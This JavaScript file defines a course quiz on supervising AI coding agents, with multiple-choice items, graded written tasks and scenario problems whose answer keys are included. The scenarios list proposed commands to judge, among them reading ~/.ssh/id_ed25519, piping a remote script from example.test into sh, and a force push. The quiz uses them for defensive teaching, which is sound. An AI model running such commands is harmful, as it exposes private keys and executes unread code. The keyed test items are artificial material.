import { ask, defineWeeklyTest, task } from './define.js';

export const week10 = defineWeeklyTest({
  week: 10,
  choose: [
    {
      label: 'Adapting a saved prompt',
      lessonIds: ['week-5-day-7'],
      questions: [
        ask(
          'You take a bug prompt from your library. It still names the files of your last project. What do you do first?',
          'Put in the files and the facts of the present project.',
          [
            'Send it as it is, since the AI will see what you mean.',
            'Keep the old files, and add a line that asks for speed.',
            'Copy the old files over, so that the prompt fits again.',
          ],
        ),
        ask(
          'Why does a prompt template hold placeholders such as <FILE> and <ERROR TEXT>?',
          'They remind you what to fill in for the task at hand.',
          [
            'They tell the AI to choose a fitting file on its own.',
            'They hide the template from other people on your team.',
            'They should stay in the prompt, so that it is general.',
          ],
        ),
        ask(
          'A saved prompt says “leave the database alone”. Your new task is to add a table to the database. What do you do with that line?',
          'Take it out, as it goes against the task you have now.',
          [
            'Leave it in, as a saved prompt has proven that it works.',
            'Leave it in, and hope that the AI will see the mistake.',
            'Change the task, as the template has to stay the same.',
          ],
        ),
      ],
    },
    {
      label: 'Rules worth writing down',
      lessonIds: ['week-5-day-7'],
      questions: [
        ask(
          'Which line is the most useful one in a project rules file?',
          'Put every date helper in src/dates.js and reuse it.',
          [
            'Always write clean code of a high professional level.',
            'Fix the typing error on the start page before Friday.',
            'Log in to the test database with the password below.',
          ],
        ),
        ask(
          'Four lines are proposed for a project rules file. Which one is a task for one day and belongs elsewhere?',
          'Change the phone number on the contact page.',
          [
            'Use the colours in theme.css for every new page.',
            'Run npm test after every change you make.',
            'Ask before you add a package to this project.',
          ],
        ),
        ask(
          'Your project moved from npm to pnpm last month. The rules file still tells the AI to use npm. What do you do?',
          'Correct the line now, as the AI may well follow it.',
          [
            'Leave the line, as the AI always spots an old rule.',
            'Go back to npm, as the rules file has the last word.',
            'Delete the file, as one old line makes it useless.',
          ],
        ),
      ],
    },
    {
      label: 'How much an agent may do alone',
      lessonIds: ['week-5-day-8'],
      questions: [
        ask(
          'You use an AI agent for the first time, in a project you care about. Which setting do you choose?',
          'It asks me before each command and file change.',
          [
            'It runs on its own, and I read a summary at the end.',
            'It runs on its own, but only while I am in the room.',
            'It asks me only when it is unsure about a command.',
          ],
        ),
        ask(
          'Which command is the safest one to allow for good, so that the agent stops asking?',
          'git status, which lists the files that have changed.',
          [
            'npm install, which gets packages from the internet.',
            'git push, which sends your commits to a shared server.',
            'rm -rf build, which deletes a folder and its files.',
          ],
        ),
        ask(
          'Where is it acceptable to give an agent full access without any questions?',
          'In a throwaway sandbox that holds nothing of value.',
          [
            'In your main project, once the agent has done well twice.',
            'In your home folder, as long as you know the agent well.',
            'In a customer’s project, if the deadline is very close.',
          ],
        ),
      ],
    },
    {
      label: 'Keeping the agent in the project folder',
      lessonIds: ['week-5-day-8'],
      questions: [
        ask(
          'Your agent works in the folder ~/projects/menu-app. Which request reaches outside the project?',
          'Read the file ../tax-app/config.json as an example.',
          [
            'Read the file src/menu.js to find the price function.',
            'Create the file tests/menu.test.js for the new rule.',
            'Change the file ./styles/menu.css to move the title.',
          ],
        ),
        ask(
          'To add a button to a page, the agent wants to read the .ssh folder in your home folder. What do you answer?',
          'Refuse: the keys in there have no link to the button.',
          [
            'Approve: reading a file can never do any harm to you.',
            'Approve: an agent needs the keys to edit a web page.',
            'Refuse once, and approve if it asks for a second time.',
          ],
        ),
        ask(
          'You want an agent to change your recipe app. In which folder do you start it?',
          'In the folder of the recipe app, and nowhere above.',
          [
            'In the home folder, so it can find all it might need.',
            'On the desktop, so you can see each new file at once.',
            'Above all your projects, so it can copy good ideas.',
          ],
        ),
      ],
    },
    {
      label: 'A clean start before the agent runs',
      lessonIds: ['week-5-day-8'],
      questions: [
        ask(
          'You have changes of your own that are still uncommitted. What do you do before the agent starts its task?',
          'Commit them, so your work and the agent’s stay apart.',
          [
            'Leave them, so the agent can finish them along the way.',
            'Delete them, so the agent starts from an empty page.',
            'Describe them to the agent, so that it keeps them safe.',
          ],
        ),
        ask(
          'The agent’s result is useless. You committed your own work just before the task. What does that give you?',
          'A known good state that you can go back to.',
          [
            'A proof that the agent has changed no file.',
            'A copy that the agent will repair by itself.',
            'A record of each command the agent has run.',
          ],
        ),
        ask(
          'Which message from “git status” tells you that an agent can start from a clean base?',
          'nothing to commit, working tree clean',
          [
            'Changes to be committed: src/menu.js',
            'Untracked files: notes.txt, menu-2.js',
            'Changes not staged for commit: app.js',
          ],
        ),
      ],
    },
    {
      label: 'Formatter, linter or type checker',
      lessonIds: ['week-5-day-9'],
      questions: [
        ask(
          'You pass a piece of text to a function that takes a number. Which tool is made to find this before the code runs?',
          'A type checker, which looks at the kinds of values.',
          [
            'A formatter, which looks at spaces and line breaks.',
            'A spell checker, which looks at the words you use.',
            'A package manager, which looks at what is installed.',
          ],
        ),
        ask(
          'Half of your files use tabs, the other half use spaces. Which tool is made to give them all the same layout?',
          'A formatter, which rewrites how the code is laid out.',
          [
            'A type checker, which compares the kinds of values.',
            'A test runner, which runs all of your tests in a row.',
            'A debugger, which stops the program at a chosen line.',
          ],
        ),
        ask(
          'A variable is created, but nothing ever uses it. Which tool is made to point out likely mistakes like this?',
          'A linter, which looks for risky or useless code.',
          [
            'A formatter, which looks at how the code is laid out.',
            'A test runner, which looks for tests that have failed.',
            'A package manager, which looks for newer packages.',
          ],
        ),
      ],
    },
    {
      label: 'Reading the output of a check',
      lessonIds: ['week-5-day-9'],
      questions: [
        ask(
          'A check prints: “src/bill.js 21:8 error: tax is assigned a value but never used”. Where do you look?',
          'In src/bill.js, on line 21, at the variable tax.',
          [
            'In src/bill.js, on line 8, at the variable tax.',
            'In src/tax.js, on line 21, at the variable bill.',
            'In src/bill.js, on lines 8 to 21, at each variable.',
          ],
        ),
        ask(
          'A type check prints nine errors for one file. What is the best way to begin?',
          'Fix the first one, then run the check once more.',
          [
            'Fix the last one, as it is the newest of them all.',
            'Fix the longest one, as it is always the cause.',
            'Delete the file, as nine errors are past repair.',
          ],
        ),
        ask(
          'A line from the linter ends with “no-unused-vars”. What is that part?',
          'The name of the rule, which you can look up.',
          [
            'The name of the variable that you have to fix.',
            'The name of the file in which the problem sits.',
            'The new code that you should paste in there.',
          ],
        ),
      ],
    },
    {
      label: 'Changes nobody asked for',
      lessonIds: ['week-5-day-10'],
      questions: [
        ask(
          'You asked for a new sort button. The change also rewrites the login page. What do you do with the login part?',
          'Ask for it to be taken out, as it is separate work.',
          [
            'Accept it, as a new login page is bound to be better.',
            'Accept it, as going back would cost the AI more time.',
            'Ignore it, as you only have to review the sort button.',
          ],
        ),
        ask(
          'You asked for a new page title. The diff also gives twenty functions new names, because “it looks cleaner”. What do you do?',
          'Send those parts back, as they have no link to the task.',
          [
            'Keep them, as clean names are always worth a big change.',
            'Skip them in the review, as new names can break nothing.',
            'Keep them, as the AI gave a reason for what it changed.',
          ],
        ),
        ask(
          'You asked for a new footer. The change adds a package to package.json without a word about it. What is your first step?',
          'Ask what it is for, and prefer the footer without it.',
          [
            'Install it, as a package in that list must be needed.',
            'Skip that file, as it only holds settings for the app.',
            'Approve it, and remove the package at a quieter time.',
          ],
        ),
      ],
    },
    {
      label: 'Useful review comments',
      lessonIds: ['week-5-day-10'],
      questions: [
        ask(
          'Four people comment on the same change. Which comment helps the author most?',
          'cart.js, line 8: the empty check is gone. Please restore it.',
          [
            'cart.js looks wrong to me. Please take another look at it.',
            'Why would anybody ever write it like that? Please fix this.',
            'I would have done all of this in another way, but never mind.',
          ],
        ),
        ask(
          'What should a review comment contain?',
          'The place, the problem and the change you want.',
          [
            'The name of the author and the mistakes made before.',
            'The general feeling you had while reading the code.',
            'The length of the change and the time it has taken.',
          ],
        ),
        ask(
          'You wrote the comment “This is bad.” How do you make it helpful?',
          'Name the line, say what breaks and what should be done.',
          [
            'Write it in capital letters, so that it gets noticed.',
            'Add a friendly word, and leave the rest as it stands.',
            'Put it under each file, so that nothing is overlooked.',
          ],
        ),
      ],
    },
    {
      label: 'Approve, request changes or start over',
      lessonIds: ['week-5-day-10'],
      questions: [
        ask(
          'A change does what you asked, but it removes the check for empty names. The rest is fine. What do you decide?',
          'Request changes, and name the check to restore.',
          [
            'Approve, as most of the change does what you wanted.',
            'Start over, as one fault makes all of it worthless.',
            'Approve, and put the check on a list for next month.',
          ],
        ),
        ask(
          'You asked for a search box. The change touches 41 files, mostly for other things, and you are lost in it. What do you decide?',
          'Start over, with a narrower request for the search box.',
          [
            'Approve, as such a big change must have good reasons.',
            'Approve, as long as the search box appears on the page.',
            'Request changes, but only for the colour of the box.',
          ],
        ),
        ask(
          'When is a change ready for “approve”?',
          'You can explain each part, and all the checks pass.',
          [
            'The AI says it is done, and the code looks tidy.',
            'The app starts, and the change has only a few lines.',
            'The tests pass, so there is no need to read the code.',
          ],
        ),
      ],
    },
    {
      label: 'The parts of a test',
      lessonIds: ['week-5-day-11'],
      questions: [
        ask(
          'What does this line in a test do: “expect(total(cart)).toBe(30)”?',
          'It compares the real result with the value you want.',
          [
            'It sets the total of the cart to 30 before the test.',
            'It runs the function 30 times to look for a mistake.',
            'It names the group of tests that belong to the cart.',
          ],
        ),
        ask(
          'A test builds a cart with two items, calls total(cart), and compares the result with 30. Which step is the call of total(cart)?',
          'The act step, as it does the one thing being tested.',
          [
            'The arrange step, as it prepares the data for the test.',
            'The assert step, as it decides if the test has passed.',
            'The cleanup step, as it puts the cart back as it was.',
          ],
        ),
        ask(
          'A test creates a user who is 15 years old, before it calls anything. Which step is this?',
          'The arrange step, as it sets up the starting state.',
          [
            'The act step, as it runs the code that is under test.',
            'The assert step, as it checks the age of the user.',
            'The report step, as it shows the result of the test.',
          ],
        ),
      ],
    },
    {
      label: 'Testing the edges of a rule',
      lessonIds: ['week-5-day-11'],
      questions: [
        ask(
          'A parcel may weigh up to and including 20 kg. Which pair of test values checks this limit best?',
          '20 kg, which is allowed, and 20.1 kg, which is refused.',
          [
            '5 kg, which is allowed, and 10 kg, which is allowed too.',
            '1 kg, which is allowed, and 500 kg, which is refused.',
            '15 kg, which is allowed, and 40 kg, which is refused.',
          ],
        ),
        ask(
          'A password needs 8 or more characters. By mistake, the code asks for more than 8. Which test finds this bug?',
          'A password of exactly 8 characters should be accepted.',
          [
            'A password of exactly 7 characters should be refused.',
            'A password of exactly 9 characters should be accepted.',
            'A password of exactly 20 characters should be accepted.',
          ],
        ),
        ask(
          'A team has 2 to 6 players. Which list of tests covers both edges of the rule?',
          '1 refused, 2 accepted, 6 accepted, 7 refused',
          [
            '2 accepted, 3 accepted, 4 accepted, 5 accepted',
            '0 refused, 3 accepted, 5 accepted, 9 refused',
            '1 refused, 2 accepted, 3 accepted, 4 accepted',
          ],
        ),
      ],
    },
  ],
  write: [
    {
      label: 'Four questions before you approve',
      lessonIds: ['week-5-day-8'],
      tasks: [
        task(
          'Name the four questions you answer before you approve a command from an agent, and say why each one matters.',
          'Where does it run (only in the project folder)? What does it change (files, packages, database, Git history, network)? Can I undo it (if not, it needs a very good reason)? Did I ask for this (if not, the agent has drifted from the task)? Other words with the same meaning count. Each with a reason is worth a quarter; without a reason 15.',
        ),
        task(
          'An agent wants to run a command you have never seen. Which four things do you find out before you decide? Give a reason for each.',
          'Where it runs (only in the project folder), what it changes (files, packages, data, Git history, network), whether it can be undone, and whether it belongs to what you asked for. Other words with the same meaning count. Each with a fitting reason is worth a quarter; without a reason 15.',
        ),
        task(
          'An agent proposes “rm -rf build” in your project. Write down the four questions you ask before you approve a command, and answer each one for this case.',
          'Where: in the project folder, so the path must be right. What: deletes the folder build with all its content. Undo: no, but it is fine if the folder is generated and can be built again. Asked for: only if it helps the present task. A sensible “I would check this first” counts. Each question with its answer is worth a quarter; without an answer 15.',
        ),
      ],
    },
    {
      label: 'What belongs in a project rules file',
      lessonIds: ['week-5-day-7'],
      tasks: [
        task(
          'Name five kinds of information that belong in a project rules file. Give a short example for each.',
          'Five of: overview and goals; stack and structure (languages, folders, key files); conventions (names, patterns); constraints (what must not change, no new packages); review and testing; safety and private data; way of working or agent permissions. Other words with the same meaning count. Each with a concrete example is worth 20; without one 12.',
        ),
        task(
          'Your project has no rules file yet. Which five topics would you cover, and what could the AI do wrong without each one?',
          'Five of: overview and goals; stack and structure; conventions; constraints (what must not change, no new packages); review and testing; safety and private data; way of working or agent permissions. Other words with the same meaning count. Each with a fitting mistake, such as the wrong framework or a new package, is worth 20; without one 12.',
        ),
        task(
          'Write five rules for the rules file of a web shop. Each rule should cover a different topic; name the topic next to it.',
          'Five concrete rules on different topics out of: overview and goals; stack and structure; conventions; constraints; review and testing; safety and private data; way of working or agent permissions. Invented file names are fine. Each is worth 20. A vague rule such as “write clean code”, a one-day task or a repeated topic is worth at most 8.',
        ),
      ],
    },
    {
      label: 'Fixing the cause of a finding',
      lessonIds: ['week-5-day-9'],
      tasks: [
        task(
          'What is the difference between fixing a problem that a check has found and silencing it? Name two ways in which an AI may silence one.',
          'Fixing changes the code so that the problem is gone; silencing only turns the alarm off, and the problem stays. Two ways out of: disable comment (eslint-disable, @ts-ignore), the type any, looser configuration, deleting the checked code or test. The difference is worth half, each way a quarter.',
        ),
        task(
          'An AI made a type error disappear with the comment “@ts-ignore”. Why is this no fix, what do you ask for instead, and which other shortcut would you forbid?',
          'The comment only hides the error; the wrong value is still there and can fail when the app runs. Ask to fix the cause, such as converting or checking the value, and to run the check again. Another shortcut: any, looser configuration, other disable comments, deleting the checked code. Each of the three is worth a third.',
        ),
        task(
          'A friend says: “The linter is quiet again, so the AI has solved the problem.” Name two ways in which this can be false, and say how your friend can find out.',
          'Two ways out of: a disable comment, a rule turned off or loosened in the configuration, the type any, the checked code deleted. “The code can still do the wrong thing” also counts as one. The friend finds out by reading the diff for how the problem went away. Each of the three is worth a third.',
        ),
      ],
    },
    {
      label: 'Proving that a test works',
      lessonIds: ['week-5-day-11'],
      tasks: [
        task(
          'You have written a test, and it passes. How do you prove that it can catch a bug? Describe the steps, and say why a passing test alone proves little.',
          'Steps: break the code on purpose, run the test and see it fail for the right reason, undo the break and see it pass again. A passing test alone proves little because it may pass whatever the code does, for example without a real check. The steps are worth 60, the reason 40. Forgetting to undo the break costs 15.',
        ),
        task(
          'Name two signs of a test that proves nothing. Then describe how you check whether a test can really catch a bug.',
          'Two signs out of: no expect, a check that is always true, an expected value copied from the output of the code, testing a fake in place of the real code, a forgotten skip or only. Check: break the code on purpose, see the test fail, undo the break. Each sign is worth 25, the check 50. Forgetting to undo the break costs 15.',
        ),
        task(
          'An AI wrote ten tests, and all of them pass at once. Why is this no proof that they are good? Describe what you do to find out, step by step.',
          'They may pass whatever the code does: no real check, always true, or expected values copied from the code. To find out: read the checks, break the code on purpose, see whether a test fails for the right reason, undo the break and run them again. The reason is worth 40, the steps 60. Without breaking the code: at most 60.',
        ),
      ],
    },
  ],
  solve: {
    topics: [
      { label: 'Decide on an agent’s commands', lessonIds: ['week-5-day-8'] },
      { label: 'Explain a failing test', lessonIds: ['week-5-day-11'] },
      { label: 'Review a diff', lessonIds: ['week-5-day-10'] },
      { label: 'Send the work back', lessonIds: ['week-5-day-9', 'week-5-day-10'] },
    ],
    problems: [
      {
        title: 'A day in the car park',
        story:
          'Inês runs a car park in Porto. For her app in ~/park, she asked an agent: “Each started hour costs 2 euros, but a day costs at most 15 euros.”',
        material: [
          {
            heading: 'Commands the agent wants to run',
            lines: [
              'A: cat src/price.js     B: npm install price-wizard',
              'C: git reset --hard     D: npm test',
            ],
          },
          {
            heading: 'Test report',
            lines: [
              '✗ price > charges at most 15 euros for 24 hours',
              'AssertionError: expected 48 to be 15 (src/price.test.js:12)',
            ],
          },
          {
            heading: 'The diff (+ added, - removed)',
            lines: [
              'src/price.js:       + return Math.ceil(hours) * 2;',
              'src/price.js:       - if (hours <= 0) throw new Error("Invalid stay");',
              'src/price.test.js:  - it("refuses a stay of 0 hours", ...)',
              'src/theme.css:      14 lines changed',
            ],
          },
        ],
        tasks: [
          task(
            'Decide on each of the commands A to D: approve, refuse, or ask first. Give a reason for each one.',
            'A: approve, only reads a project file. B: refuse or ask first; an unknown package nobody asked for. C: refuse, or first ask to see what would be lost; it throws away uncommitted work for good. D: approve, runs the tests of the project. Each with a reason is worth a quarter; without a reason 10. Approving C is a serious fault: at most 50.',
          ),
          task(
            'Explain the test report. Which rule is broken, what did the test want, what did the code give, and which line of the diff is the cause?',
            'Broken rule: a day costs at most 15 euros. The test wanted 15, the code gave 48 (24 hours at 2 euros). Cause: the new line in price.js multiplies the hours, but has no upper limit. Each of the four is worth a quarter. Swapping wanted and given costs 30. Blaming the test: at most 40.',
          ),
          task(
            'Compare the diff with the request. Name three changes that should not be there, and why each one is a problem. Which one would you put first?',
            'The check for 0 or fewer hours is removed, so invalid stays are accepted. The test for 0 hours is removed, so nobody notices. theme.css has changed, although nobody asked. The removed check comes first (or its removed test), not the colours. Each change with its problem is worth 30, the order 10.',
          ),
          task(
            'Write the message that sends this work back to the agent. Say what must change, forbid one shortcut, and ask for proof.',
            'What must change: add the limit of 15 euros, restore the check for 0 hours and its test, undo theme.css. One forbidden shortcut, such as deleting or changing tests. Proof: a new test run with its output, or the new diff. The changes are worth 60, the shortcut and the proof 20 each. Only “fix it”: at most 20.',
          ),
        ],
      },
      {
        title: 'Guest number 81',
        story:
          'Kofi rents out a hall in Accra. For his app in ~/hall, he asked an agent: “Staff can add guests to the list, but at most 80.”',
        material: [
          {
            heading: 'Commands the agent wants to run',
            lines: [
              'A: git diff               B: sudo pip install guest-magic',
              'C: cat ~/.ssh/id_ed25519  D: pytest tests/test_guests.py',
            ],
          },
          {
            heading: 'Test report',
            lines: [
              'FAILED tests/test_guests.py::test_list_stops_at_80',
              'The test adds 81 guests. Expected: 80 on the list. Received: 81',
            ],
          },
          {
            heading: 'The diff (+ added, - removed)',
            lines: [
              'guests.py:       + if len(guests) <= 80: guests.append(name)',
              'guests.py:       - if not user.is_staff: return "forbidden"',
              'test_guests.py:  - def test_visitor_cannot_add_guests(): ...',
              'settings.py:     - DEBUG = False   + DEBUG = True',
            ],
          },
        ],
        tasks: [
          task(
            'Decide on the commands A, B, C and D: approve, refuse, or ask first. Give a reason for each decision.',
            'A: approve, only shows what has changed. B: refuse or ask first; administrator rights and an unknown package nobody asked for. C: refuse; prints a private key from outside the project. D: approve, runs tests of the project. Each with a reason is worth a quarter; without a reason 10. Approving C is a serious fault: at most 50.',
          ),
          task(
            'Explain the test report. Which rule is broken, what did the test want, what did the code give, and what is wrong in the line that adds a guest?',
            'Broken rule: at most 80 guests. The test wanted 80 on the list, the code gave 81. Cause: “<= 80” is still true when 80 guests are on the list, so one more is added; it has to be “< 80”. Each of the four is worth a quarter. Swapping wanted and given costs 30. Blaming the test: at most 40.',
          ),
          task(
            'Compare the diff with the request. Name three changes that should not be there, and say why each is a problem. Which one is the most serious?',
            'The staff check is removed, so anyone can add guests. The test for visitors is removed, so nobody notices. DEBUG is turned on, which nobody asked for and which can show internal details. The staff check (or its test) is the most serious; DEBUG counts too with a good reason. Each change with its problem is worth 30, the choice 10.',
          ),
          task(
            'Write the message Kofi sends back to the agent. Say what must change, forbid one shortcut, and ask for proof.',
            'What must change: stop at 80 guests (“< 80”), restore the staff check and its test, set DEBUG back to False. One forbidden shortcut, such as deleting or changing tests. Proof: a new test run with its output, or the new diff. The changes are worth 60, the shortcut and the proof 20 each. Only “fix it”: at most 20.',
          ),
        ],
      },
      {
        title: 'The bike in the workshop',
        story:
          'Mei rents out bikes in Tainan. For her app in ~/bikes, she asked an agent: “Show how many bikes are free. Bikes in repair do not count as free.”',
        material: [
          {
            heading: 'Commands the agent wants to run',
            lines: [
              'A: npm run lint                              B: git push --force',
              'C: curl https://example.test/fix.sh | sh     D: git checkout -b free-bikes',
            ],
          },
          {
            heading: 'Test report',
            lines: [
              '✗ countFree > leaves out bikes in repair',
              'AssertionError: expected 5 to be 4 (src/bikes.test.ts:18)',
            ],
          },
          {
            heading: 'The diff (+ added, - removed)',
            lines: [
              'src/bikes.ts:       + return bikes.filter((bike) => !bike.rented).length;',
              'src/bikes.ts:       + // @ts-ignore   (above a line that reads a date)',
              'src/bikes.test.ts:  it("leaves out rented bikes") is now it.skip(...)',
              'package.json:       + a package called "bike-count"',
            ],
          },
        ],
        tasks: [
          task(
            'What do you answer to each of the commands A to D: approve, refuse, or ask first? Give a reason every time.',
            'A: approve, only checks the code. B: refuse, or ask first; it can overwrite shared history, a normal push will do. C: refuse; runs an unread script from the internet. D: approve, makes a new branch and is easy to undo. Each with a reason is worth a quarter; without a reason 10. Approving B or C is a serious fault: at most 50.',
          ),
          task(
            'Explain the test report. Which rule is broken, what did the test want, what did the code give, and what is missing in the line that counts the bikes?',
            'Broken rule: bikes in repair do not count as free. The test wanted 4, the code gave 5. Cause: the filter only leaves out rented bikes and never looks at repair. Each of the four is worth a quarter. Swapping wanted and given costs 30. Blaming the test: at most 40.',
          ),
          task(
            'Look at the diff. Besides the wrong count, name three changes you would not accept, and say why each is a problem. Which decision do you make?',
            '@ts-ignore hides a type error and does not fix it. it.skip turns a test off, so rented bikes are no longer checked. A new package that nobody asked for or explained. Decision: request changes; starting over with a narrower request is also fair. Each change with its problem is worth 30, the decision 10. Approving: at most 40.',
          ),
          task(
            'Write the message Mei sends back to the agent. Say what must change, forbid one shortcut, and ask for proof.',
            'What must change: leave out bikes in repair, fix the type error and remove @ts-ignore, turn the skipped test on again, remove the package. One forbidden shortcut, such as disable comments or skipped tests. Proof: new output of the tests or checks. The changes are worth 60, the shortcut and the proof 20 each. Only “fix it”: at most 20.',
          ),
        ],
      },
    ],
  },
});
